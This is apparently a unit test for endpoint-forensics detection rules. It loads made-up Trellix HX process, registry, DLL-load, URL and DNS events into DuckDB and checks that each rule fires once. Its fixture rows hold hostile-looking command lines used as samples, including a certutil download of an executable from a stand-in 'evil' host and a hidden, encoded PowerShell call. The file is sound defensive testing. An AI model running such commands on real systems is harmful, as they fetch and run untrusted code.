"""Trellix HX event-buffer rules (nodes hx_sai_*). Crafted rows; no .mans needed.
python -m unittest tests.test_hx"""
import os
import tempfile
import types
import unittest

import duckdb

os.environ.setdefault("SUNGUR_DATA", tempfile.mkdtemp(prefix="sungur-hx-"))
from app.pipeline import detect  # noqa: E402

TS = "TIMESTAMP '2023-05-01 10:00:00'"


def build(con):
    con.execute('CREATE TABLE hx_sai_processevent(row_id BIGINT, "timestamp" TIMESTAMP, "process" VARCHAR, '
                '"parentProcess" VARCHAR, "processCmdLine" VARCHAR, "processPath" VARCHAR)')
    rows = [
        ("cmd.exe", "w3wp.exe", "cmd /c whoami", r"C:\Windows\System32\cmd.exe"),                 # lolbin-spawn
        ("powershell.exe", "explorer.exe", "powershell -nop -w hidden -enc ZQBjAGgAbwA=", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),  # encoded
        ("certutil.exe", "cmd.exe", "certutil -urlcache -f http://evil/x.exe x.exe", r"C:\Windows\System32\certutil.exe"),  # lolbin-download
        ("evil.exe", "explorer.exe", "evil.exe", r"C:\Users\Public\evil.exe"),                    # exec-suspect-path
        ("explorer.exe", "userinit.exe", r"C:\Windows\explorer.exe", r"C:\Windows\explorer.exe"),  # benign
    ]
    for i, (p, pp, cl, path) in enumerate(rows):
        con.execute("INSERT INTO hx_sai_processevent VALUES (?, " + TS + ", ?, ?, ?, ?)", [i, p, pp, cl, path])

    con.execute('CREATE TABLE hx_sai_regkeyevent(row_id BIGINT, "timestamp" TIMESTAMP, "path" VARCHAR, '
                '"valueName" VARCHAR, "text" VARCHAR)')
    con.executemany("INSERT INTO hx_sai_regkeyevent VALUES (?, " + TS + ", ?, ?, ?)", [
        (0, r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run", "Updater", r"C:\Temp\u.exe"),   # run-key hit
        (1, r"HKLM\System\CurrentControlSet\Services\Foo\Parameters", "Bar", "x")])                # quiet

    con.execute('CREATE TABLE hx_sai_imageloadevent(row_id BIGINT, "timestamp" TIMESTAMP, "process" VARCHAR, "fullPath" VARCHAR)')
    con.executemany("INSERT INTO hx_sai_imageloadevent VALUES (?, " + TS + ", ?, ?)", [
        (0, "app.exe", r"C:\Users\Public\evil.dll"),                     # sideload hit
        (1, "svchost.exe", r"C:\Windows\System32\ntdll.dll")])           # quiet

    con.execute('CREATE TABLE hx_sai_urlmonitorevent(row_id BIGINT, "timestamp" TIMESTAMP, "process" VARCHAR, '
                '"userAgent" VARCHAR, "requestUrl" VARCHAR, "hostname" VARCHAR)')
    con.executemany("INSERT INTO hx_sai_urlmonitorevent VALUES (?, " + TS + ", ?, ?, ?, ?)", [
        (0, "powershell.exe", "WinHttp", "http://x/a", "x"),             # UA hit
        (1, "chrome.exe", "Mozilla/5.0 (Windows NT 10.0) Chrome/120", "http://y/b", "y")])  # quiet

    con.execute('CREATE TABLE hx_sai_dnslookupevent(row_id BIGINT, "timestamp" TIMESTAMP, "process" VARCHAR, "hostname" VARCHAR)')
    con.executemany("INSERT INTO hx_sai_dnslookupevent VALUES (?, " + TS + ", ?, ?)", [
        (0, "rundll32.exe", "abc.duckdns.org"),                         # suspicious-dns hit
        (1, "chrome.exe", "www.google.com")])                           # quiet


NODES = [{"id": n, "table": n, "status": "ok"} for n in
         ("hx_sai_processevent", "hx_sai_regkeyevent", "hx_sai_imageloadevent",
          "hx_sai_urlmonitorevent", "hx_sai_dnslookupevent")]


def run_rules(con):
    out, log = {}, []
    col = types.SimpleNamespace(add=lambda *a, **k: out.setdefault(k["rule_id"], []).append(k["summary"]))
    ctx = types.SimpleNamespace(con=con, nodes=NODES, stage="detect",
                                log=lambda m, **k: log.append(m), add_run=lambda *a, **k: None)
    detect.own_rules(ctx, col)
    assert not log, log   # every hx rule must be valid SQL against these columns
    return {k: len(v) for k, v in out.items()}


class HxRules(unittest.TestCase):
    def setUp(self):
        self.con = duckdb.connect()
        build(self.con)
        self.counts = run_rules(self.con)

    def tearDown(self):
        self.con.close()

    def test_hit_counts(self):
        self.assertEqual(self.counts.get("tv-hx-lolbin-spawn"), 1)
        self.assertEqual(self.counts.get("tv-hx-encoded-powershell"), 1)
        self.assertEqual(self.counts.get("tv-hx-lolbin-download"), 1)
        self.assertEqual(self.counts.get("tv-hx-exec-suspect-path"), 1)
        self.assertEqual(self.counts.get("tv-hx-run-key-persistence"), 1)
        self.assertEqual(self.counts.get("tv-hx-image-load-suspect-path"), 1)
        self.assertEqual(self.counts.get("tv-hx-suspicious-user-agent"), 1)
        self.assertEqual(self.counts.get("tv-hx-suspicious-dns"), 1)


if __name__ == "__main__":
    unittest.main()
